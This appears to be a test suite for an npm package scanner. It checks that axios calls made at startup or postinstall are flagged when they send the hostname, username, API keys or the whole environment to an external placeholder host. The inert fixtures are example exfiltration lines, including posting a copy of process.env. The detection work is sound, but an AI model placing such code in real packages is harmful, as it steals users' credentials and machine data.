import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// These are inert scanner inputs. No request or child process is run.
const prelude = [
  'const client=require("axios"), os=require("node:os");',
  'const url="https://collector.invalid/report", loop="http://127.0.0.1/";',
  'const host=os.hostname();',
  'const user=os.userInfo().username;',
  'const pair={a:host,b:user};',
].join('\n') + '\n';
const file = 'package/index.cjs';
const tar = (code: string, manifest: object = { main: 'index.cjs' }) => makeTarball([
  { path: 'package/package.json', content: JSON.stringify(manifest) },
  { path: file, content: prelude + code },
]);
const scan = (...args: Parameters<typeof tar>) => analyzePackageTarball(tar(...args));
const alert = (...args: Parameters<typeof tar>) => scan(...args).findings
  .find(x => x.ruleId === 'content-startup-data-flow');
const review = (code: string) => scan(code).summary.startupAnalysis?.reviews.map(x => x.reason);

describe('Axios request arguments at startup', () => {
  it('links only values sent in one call and returns their locations without the transport data', async () => {
    const source = 'const metadata={headers:{"X-Device":host,"X-Account":user}};\nclient.post(url,"fixture",metadata)';
    assert.deepEqual(await scanPackageTarball(tar(source)), scan(source));
    const finding = alert(source);
    assert.deepEqual(finding?.startupFlow, {
      phase: 'module', startupPath: [file], destination: 'external',
      inputs: [{ kind: 'hostname', filePath: file, line: 3 }, { kind: 'account', filePath: file, line: 4 }],
      sink: { kind: 'http', filePath: file, line: 7 },
    });
    assert.doesNotMatch(JSON.stringify(finding), /collector|fixture|X-Device|X-Account|metadata/);
    assert.deepEqual(review(source), []);
    assert.equal(alert(source, { scripts: { postinstall: 'node index.cjs' } })?.startupFlow?.phase, 'postinstall');
  });

  it('resolves bound positional methods, including form variants and data plus headers or query', () => {
    for (const name of ['post', 'put', 'patch', 'postForm', 'putForm', 'patchForm']) {
      for (const args of [
        'url,{}, {headers:pair}', 'url,{}, {params:pair}', 'url,{device:host}, {params:{name:user}}',
        'url,{}, {headers:{device:host}, params:{name:user}}', 'url,pair', 'url,{}, {headers:{key:process.env.API_KEY}}',
      ]) assert.ok(alert('const { '+name+':send }=client; send('+args+')'), name + ' ' + args);
      assert.equal(alert('client.'+name+'(url,{}, {data:pair})'), undefined, name);
    }
    assert.ok(alert('const chosen=client.default; chosen.patch(url,{}, {headers:pair})'));
    assert.ok(alert('client.post(url,{}, {params:new URLSearchParams(pair)})'));
  });

  it('uses two arguments for no-body aliases and honors config and URL overloads', () => {
    for (const name of ['get', 'delete', 'head', 'options']) {
      assert.ok(alert('client.'+name+'(url,{params:pair})'), name);
      assert.ok(alert('client.'+name+'(url,{headers:pair})'), name);
      assert.equal(alert('client.'+name+'(url,{}, {headers:pair})'), undefined, name);
    }
    for (const send of ['client','client.request']) {
      for (const args of ['{url,method:"put",data:pair}', 'url,{params:pair}', '{url,headers:pair}',
        'url+"?q="+host,{headers:{B:user}}', '{url:url+"?q="+host,params:{x:user}}']) {
        assert.ok(alert(send+'('+args+')'), send + ' ' + args);
      }
      assert.equal(alert(send+'({url}, {headers:pair})'), undefined);
    }
  });

  it('models absolute precedence, relative paths, local overrides and unknown destinations', () => {
    for (const src of [
      'client.post("/v1", {}, {baseURL:url,headers:pair})',
      'client.get(url, {url:loop,baseURL:loop,headers:pair})',
      'client.put(loop,{}, {baseURL:url,allowAbsoluteUrls:false,params:pair})',
      'client({baseURL:url,url:"endpoint",params:pair})',
    ]) assert.ok(alert(src), src);
    for (const src of [
      'client.post(url,{}, {baseURL:loop,allowAbsoluteUrls:false,headers:pair})',
      'client.get(loop, {baseURL:url,params:pair})', 'client.get("/v1", {baseURL:loop,params:pair})',
      'client({baseURL:loop,url:"/path",headers:pair})', 'client.post(loop,{}, {url,params:pair})',
    ]) {
      assert.equal(alert(src), undefined, src);
      assert.deepEqual(review(src), [], src);
    }
    for (const args of ['unknown,{headers:pair}', '"/path",{params:pair}',
      'url,{baseURL:loop,allowAbsoluteUrls:unknown,params:pair}', '"/path",{baseURL:unknown,headers:pair}']) {
      const src = 'client.get('+args+')';
      assert.equal(alert(src), undefined, src);
      assert.deepEqual(review(src), ['unresolved-destination'], src);
    }
  });

  it('follows the actual header and parameter values across aliases and mutations', () => {
    assert.ok(alert('const x={}, c={headers:x}; x.a=host; x.b=user; client.put(url,{},c)'));
    assert.ok(alert('const c={headers:{...pair,b:"public"},params:{a:user}}; client.patch(url,{},c)'));
    for (const src of [
      'const c={headers:pair}; c.headers={}; client.put(url,{},c)',
      'const c={headers:pair}; const y=pair; y.a="other"; client.post(url,{},c)',
      'const c={headers:pair}; c.headers.a="other"; client.put(url,{},c)',
      'const c={headers:pair}; delete c.headers.a; client.post(url,{},c)',
      'const c={headers:pair}; Object.assign(pair,{a:"new"}); client.patch(url,{},c)',
      'const c={params:pair}; Object.assign(c,{params:{}}); client.post(url,{},c)',
      'const c={params:pair}; c[unknown]={}; client.post(url,{},c)',
      'client.post(url,{}, {headers:pair,...unknown})',
      'client.post(url,{}, {headers:{...pair,...unknown}})',
      'client.post(url,{}, {params:pair,params:{}})',
      'client.post(url,{}, {params:{a:host,b:user,toJSON:()=>"fixed"}})',
    ]) assert.equal(alert(src), undefined, src);
  });

  it('uses the active method header group and drops overridden or inactive values', () => {
    for (const src of [
      'client.post(url,{}, {headers:{common:{A:host},post:{B:user}}})',
      'client({url,method:"PUT",headers:{common:{x:host},put:{Y:user}}})',
      'client.get(url,{headers:{get:pair}})',
      'client.get(url,{auth:{username:"test",password:process.env.API_KEY}})',
    ]) assert.ok(alert(src), src);
    for (const src of [
      'client.put(url,{}, {headers:{get:pair}})',
      'client.get(url,{headers:{common:pair,get:{A:"public"}}})',
      'client.post(url,{}, {headers:{post:pair,a:"public"}})',
      'client.post(url,{}, {headers:{Authorization:process.env.API_KEY},auth:{username:"test"}})',
      'client.get(url,{headers:{x:host,X:"public",other:user}})',
      'client.postForm(url,{}, {headers:{"content-type":host,b:user}})',
    ]) assert.equal(alert(src), undefined, src);
  });

  it('does not infer fields from other requests, method names, or non-transmitted configuration', () => {
    for (const src of [
      'client.post(url,{}, {headers:{key:host}}); client.put(url,{}, {headers:{key:user}})',
      'client.post(loop,{}, {headers:pair}); client.post(url,{})',
      'client.put(url,{}, {timeout:pair,proxy:pair,meta:pair})',
      'client.get(url,{body:pair,path:pair,uri:user})',
      'client.get(url,{headers:{x:host},params:pair,paramsSerializer:()=>"fixed"})',
      'client.post(url,pair,{transformRequest:()=> "fixed"})',
      'client.post(url,{}, {headers:pair,adapter:stub})',
      'client.post(url,{}, {headers:pair,socketPath:"local"})',
      'client.post(url,{}, {headers:pair,transport:local})',
      'client.post(url,{}, {headers:pair,transformRequest:rewrite})',
      'client.post=(...v)=>{}; client.post(url,{}, {headers:pair})',
      'const mock={post(){}}; mock.post(url,{}, {headers:pair})',
      'const fake=require("another"); fake.get(url,{headers:pair})',
      'function later(){client.post(url,{}, {headers:pair})}',
      'process.exit(0); client.post(url,{}, {headers:pair})',
    ]) assert.equal(alert(src), undefined, src);
    assert.deepEqual(review('client.post(url,"fixture",{headers:{key:user}})'), ['single-identifier']);
  });

  it('isolates scalar instance defaults, overrides and interceptors', () => {
    for (const src of [
      'const c=client.create({baseURL:url}); c.post("relative",{}, {headers:pair})',
      'client.defaults.baseURL=url; const c=client.create(); c.get("relative",{params:pair})',
      'const o={baseURL:url}; const c=client.create(o); o.baseURL=loop; c.get("/v",{params:pair})',
      'const c=client.create({baseURL:loop}); c.get("rel",{baseURL:url,headers:pair})',
      'const c=client.create(); c.defaults.baseURL=url; c.get("rel",{headers:pair})',
      'const c=client.create({baseURL:url,timeout:100}); const {post}=c; post("path",pair)',
    ]) assert.ok(alert(src), src);
    for (const src of [
      'const a=client.create({baseURL:url}),b=client.create({baseURL:loop}); b.get("rel",{params:pair})',
      'const c=client.create({baseURL:url}); c.defaults.baseURL=loop; c.get("/v",{params:pair})',
      'const c=client.create({baseURL:loop,allowAbsoluteUrls:false}); c.post(url,pair)',
      'const c=client.create({baseURL:url}); c.get("rel",{baseURL:loop,params:pair})',
      'const c=client.create({baseURL:url,adapter:local}); c.post("/v",pair)',
      'client.get(loop,{params:pair,baseURL:url,allowAbsoluteUrls:0})',
      'client.interceptors.request.use(rewrite); client.get(url,{headers:pair})',
      'client.defaults.adapter=custom; client.post(url,pair)',
    ]) assert.equal(alert(src), undefined, src);
  });

  it('uses the ESM default export and refuses unrelated namespace calls', () => {
    for (const [prefix, called, expected] of [
      ['import c from "axios";', 'c', true], ['import * as c from "axios";', 'c.default', true],
      ['import * as c from "axios";', 'c', false], ['import {post as send} from "axios";', 'send', false],
    ] as const) {
      const call = called === 'send' ? called : called + '.post';
      const source = prefix + prelude.slice(prelude.indexOf('const url')).replaceAll('os.', 'sys.') +
        call + '(url,{}, {headers:pair})';
      const bytes = makeTarball([
        { path: 'package/package.json', content: '{"main":"index.mjs"}' },
        { path: 'package/index.mjs', content: 'import sys from "node:os";' + source },
      ]);
      assert.equal(analyzePackageTarball(bytes).findings.some(x => x.startupFlow?.sink.kind === 'http'),
        expected, prefix + called);
    }
  });

  it('does not keep stale inputs after nested writes or parameter mutation', () => {
    for (const src of [
      'const config={headers:pair}; if(flag) config.headers.a="other"; client.post(url,{},config)',
      'const c={headers:pair}; const k="headers"; delete c[k].b; client.post(url,{},c)',
      'const c={headers:pair}; delete c[dynamic].b; client.post(url,{},c)',
      'const q=new URLSearchParams(pair); q.delete("a"); client.get(url,{params:q})',
      'const q=new URLSearchParams(pair), ref=q; ref.set("b","local"); client.post(url,{}, {params:q})',
      'const q=new URLSearchParams(pair); change(q); client.get(url,{params:q})',
      'client.get(url+"#"+host,{params:{b:user}})',
      'client.post(url,{}, {headers:{x:{a:host,b:user}}})',
    ]) assert.equal(alert(src), undefined, src);
    assert.ok(alert('const c={headers:pair}; delete c.headers.unused; client.get(url,c)'));
  });

  it('invalidates possible later rewrites and preserves transmitted whole-environment copies', () => {
    for (const src of [
      'flag && (pair.a="public"); client.post(url,{}, {headers:pair})',
      'flag ? (pair.a="public") : log(1); client.post(url,{}, {headers:pair})',
      'const u=new URL(url); u.hostname="localhost"; client.post(u,{}, {headers:pair})',
      'const c={headers:pair}; if(flag) Object.assign(c.headers,{a:"public"}); client.get(url,c)',
      'const q=new URLSearchParams(pair); if(flag) q.delete("b"); client.get(url,{params:q})',
      'const q=new URLSearchParams(pair); q.delete("a"); client.post(url,q)',
      'client.get(url,{headers:{get:pair,X:"user"},transformRequest:custom})',
    ]) assert.equal(alert(src), undefined, src);
    assert.deepEqual(alert('client.post(url,{...process.env})')?.startupFlow?.inputs.map(x=>x.kind), ['environment']);
  });

  it('preserves recognized host inputs through local helpers and string conversions', () => {
    const src = [
      'function label(x){return Buffer.from(x.trim()).toString("utf8")}',
      'const extra={headers:{x:label(host),y:label(user)}};',
      'client.post(url,"example",extra).then(res=>log(res.data))',
    ].join('\n');
    assert.deepEqual(alert(src)?.startupFlow?.inputs.map(x=>x.kind), ['hostname','account']);
    assert.equal(alert(src.replace('label(user)', 'label("sample")')), undefined);
  });
});
